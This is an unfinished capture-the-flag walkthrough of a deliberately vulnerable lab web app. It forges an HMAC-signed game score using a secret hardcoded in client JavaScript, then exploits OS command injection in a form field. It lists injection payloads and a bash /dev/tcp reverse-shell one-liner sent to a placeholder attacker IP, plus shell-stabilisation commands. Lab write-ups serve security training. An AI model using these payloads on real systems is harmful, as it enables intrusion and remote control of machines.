# SQ1: The Unwinnable Game — Walkthrough (in progress)

## Recon

Ran an nmap service scan against the target box:

```
nmap -sC -sV -p- <TARGET_IP>
```

Results:
- `22/tcp` — OpenSSH 9.6p1 (not immediately useful, no creds yet)
- `31337/tcp` — unrecognized by nmap ("Elite?"), but fingerprint banner revealed it as a Flask/Werkzeug app titled **"Cypher Creek Ransom Portal"**

31337 ("eleet") is a classic joke port choice — this was the actual target.

## Flag 1 — "Claim the prize the game always promised"

Visited `http://<TARGET_IP>:31337/` — the Yeti's Ransom Portal. A mini-game awards a score, then calls `submitScore()`.

Found two JS files alongside the game:
- `/static/game.js` — game logic + score submission
- `/static/sha256.js` — a vanilla SHA-256 / HMAC-SHA256 implementation (no custom logic, just a standard crypto lib)

Key vulnerability in `game.js`:

```js
const SCORE_SECRET = "yeti-loves-round-numbers";

async function submitScore(finalScore) {
  const sig = hmacSha256Hex(SCORE_SECRET, String(finalScore));
  const res = await fetch("/api/score", {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ score: finalScore, sig }),
  });
  ...
}
```

The HMAC secret used to "sign" the score is hardcoded in client-side JS. This means anyone can forge a signature for an arbitrary score without ever playing the game.

**Exploit:** computed HMAC-SHA256(key=`yeti-loves-round-numbers`, message=`"1000"`) locally:

```python
import hmac, hashlib
secret = b"yeti-loves-round-numbers"
score = "1000"
sig = hmac.new(secret, score.encode(), hashlib.sha256).hexdigest()
# ab3e51fd9eba1914ebb987efca383ef029b2d80eddebd9a80cedb7f247bddba0
```

Sent directly to the API (bypassing the game entirely):

```http
POST /api/score HTTP/1.1
Host: <TARGET_IP>:31337
Content-Type: application/json

{"score": 1000, "sig": "ab3e51fd9eba1914ebb987efca383ef029b2d80eddebd9a80cedb7f247bddba0"}
```

Response: `won: true` → redirected to `/vault`.

**Flag 1:** `THM{never_trust_a_client_side_scoreboard}`

The secret's name ("round numbers") was itself the hint toward the winning score value (1000).

## Flag 2 — "Your first foothold on the machine" (in progress)

`/vault` page included the flag above plus a **file recovery form**:

```html
<form id="recover-form">
  <input type="text" id="household" name="household" placeholder="e.g. creekside_inn">
  <button type="submit">Recover</button>
</form>
```

Backed by `/static/vault.js` (calls some `/api/...` recovery endpoint with the household name as a parameter). Output is echoed back into the page (`#recover-output`), including the server's own status messages like:

```
[recover] searching the Cypher Stream for '<household>'...
[recover] no bundle for '<household>' in the stream.
```

### Command injection confirmed

Tested injection in the `household` field:

| Payload | Result |
|---|---|
| `; id` | App's own output appended, THEN `uid=1001(relay) gid=1001(relay) groups=1001(relay)` |
| `\| id` | Same `id` output returned cleanly |
| `$(id)` / `` `id` `` | Substituted inline into the app's own search string (confirms shell substitution happens, but output gets swallowed into the household string rather than appended separately) |
| `&& id` | Works, output appended after the app's normal "no bundle" messages |

This confirms **OS command injection** in the household parameter, executing as the **`relay`** user (uid=1001).

### Reverse shell

- Started a listener on the AttackBox: `nc -lvnp 4444` (using AttackBox's `ens5` IP, found via `ip a`)
- Injected via the household field (sent through Burp to preserve special characters):

```
; bash -c 'bash -i >& /dev/tcp/<ATTACKBOX_IP>/4444 0>&1'
```

**Status: in progress** — getting the shell to connect reliably (AttackBox IP changes on restart, must stay in sync between listener and payload). Once stable, next steps:

- Confirm shell: `id`, `whoami`, `hostname`, `pwd`
- Stabilize shell: `python3 -c 'import pty; pty.spawn("/bin/bash")'`, then `Ctrl+Z`, `stty raw -echo; fg`, Enter x2
- Look for Flag 2 in `relay`'s home directory / nearby

## Remaining objectives (not yet reached)

- **Flag 2** — first foothold (expected once reverse shell as `relay` lands)
- **Flag 3** — "The relay left notes to itself" → check `~/.bash_history`, notes/readme files in `relay`'s home, and the recovery app's own source code once readable
- **Flag 4** — "The same recipe, every time" → check `crontab -l`, `/etc/cron.d/`, `/etc/crontab` for a scheduled job (classic priv-esc path)
- **Flag 5** — "Who really runs the relay" → likely tied to whoever's account/config is reachable after escalating past `relay`